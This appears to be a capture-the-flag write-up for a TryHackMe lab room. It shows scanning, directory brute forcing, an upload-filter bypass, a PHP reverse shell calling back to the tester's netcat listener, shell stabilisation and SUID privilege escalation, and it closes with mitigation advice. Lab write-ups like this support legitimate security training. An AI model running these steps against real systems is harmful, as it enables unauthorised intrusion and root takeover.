# Vuln University - TryHackMe Writeup

## Overview

**Room:** Vuln University

**Platform:** TryHackMe

**Difficulty:** Easy

**Category:** Web Exploitation, Privilege Escalation, Linux

---

# Objective

The goal of this room is to:

- Perform network reconnaissance
- Enumerate services
- Exploit a vulnerable web application
- Gain an initial shell
- Escalate privileges to root
- Capture the user and root flags

---

# Skills Learned

- Nmap Scanning
- Web Enumeration
- Gobuster Directory Brute Forcing
- File Upload Exploitation
- Reverse Shell Generation
- Netcat Listener
- Linux Enumeration
- SUID Privilege Escalation

---

# Tools Used

- Nmap
- Gobuster
- Burp Suite (Optional)
- Netcat
- Python
- PentestMonkey PHP Reverse Shell
- Find

---

# Step 1 - Reconnaissance

Start by scanning the target.

```bash
nmap -sC -sV -A <TARGET_IP>
```

Example:

```bash
nmap -sC -sV -A 10.10.10.10
```

### Scan Results

Open ports discovered:

| Port | Service |
|-------|----------|
|21|FTP|
|22|SSH|
|80|HTTP|
|3128|Squid Proxy|

---

# Step 2 - Web Enumeration

Open the website.

```
http://TARGET_IP
```

Browse the pages.

Look for:

- Upload page
- Login pages
- Hidden directories

---

# Step 3 - Directory Enumeration

Run Gobuster.

```bash
gobuster dir -u http://TARGET_IP \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Useful directories discovered:

```
/images
/css
/js
/internal
```

The important directory is:

```
/internal
```

---

# Step 4 - Discover the Upload Page

Navigate to

```
http://TARGET_IP/internal/
```

A file upload form is available.

Attempt to upload:

```
shell.php
```

The upload is blocked.

---

# Step 5 - Bypass File Upload Restrictions

Rename the payload.

Examples:

```
shell.phtml
shell.php5
shell.pht
```

The room accepts:

```
shell.phtml
```

---

# Step 6 - Generate Reverse Shell

Download PentestMonkey's PHP reverse shell.

Edit these values.

```php
$ip = "YOUR_IP";
$port = 4444;
```

Save the file as:

```
shell.phtml
```

---

# Step 7 - Start Netcat Listener

```bash
nc -lvnp 4444
```

---

# Step 8 - Upload the Reverse Shell

Upload

```
shell.phtml
```

Locate the uploaded file.

Example:

```
http://TARGET_IP/internal/uploads/shell.phtml
```

Visit the file.

A reverse shell connects.

---

# Step 9 - Stabilize the Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Press:

```
CTRL + Z
```

Run:

```bash
stty raw -echo
fg
```

Then:

```bash
export TERM=xterm
```

---

# Step 10 - Enumerate the System

Check:

```bash
whoami
hostname
id
pwd
```

Find SUID binaries.

```bash
find / -perm -4000 -type f 2>/dev/null
```

Interesting result:

```
/bin/systemctl
```

(or another SUID binary depending on the room version)

---

# Step 11 - Privilege Escalation

Search GTFOBins.

```
https://gtfobins.github.io/
```

Locate the privilege escalation technique for the discovered SUID binary.

Execute the exploit.

Gain a root shell.

Verify:

```bash
whoami
```

Output:

```
root
```

---

# Step 12 - Capture the Flags

Locate the user flag.

```bash
find / -name user.txt 2>/dev/null
```

Locate the root flag.

```bash
find / -name root.txt 2>/dev/null
```

Display:

```bash
cat user.txt
cat root.txt
```

---

# Commands Used

Recon

```bash
nmap -sC -sV -A TARGET_IP
```

Directory Enumeration

```bash
gobuster dir -u http://TARGET_IP -w WORDLIST
```

Listener

```bash
nc -lvnp 4444
```

Shell Stabilization

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

Privilege Escalation Enumeration

```bash
find / -perm -4000 -type f 2>/dev/null
```

---

# Attack Chain

Recon
↓

Port Scan
↓

Website Enumeration
↓

Directory Enumeration
↓

Hidden Upload Page
↓

Upload Bypass
↓

Reverse Shell
↓

Shell Stabilization
↓

Linux Enumeration
↓

SUID Discovery
↓

Privilege Escalation
↓

Root Access

---

# Key Takeaways

- Never trust client-side upload validation.
- Restrict executable uploads.
- Validate file extensions securely.
- Remove dangerous SUID permissions where unnecessary.
- Always enumerate thoroughly after gaining an initial shell.
- GTFOBins is invaluable for privilege escalation.

---

# Mitigation

- Restrict executable file uploads.
- Validate MIME types server-side.
- Disable execution in upload directories.
- Remove unnecessary SUID permissions.
- Keep systems updated.
- Apply least-privilege principles.

---

# References

- PentestMonkey PHP Reverse Shell
- GTFOBins
- Nmap Documentation
- Gobuster Documentation

---

# Disclaimer

This write-up is intended for educational purposes only. The techniques demonstrated were performed in a legal lab environment provided by TryHackMe.
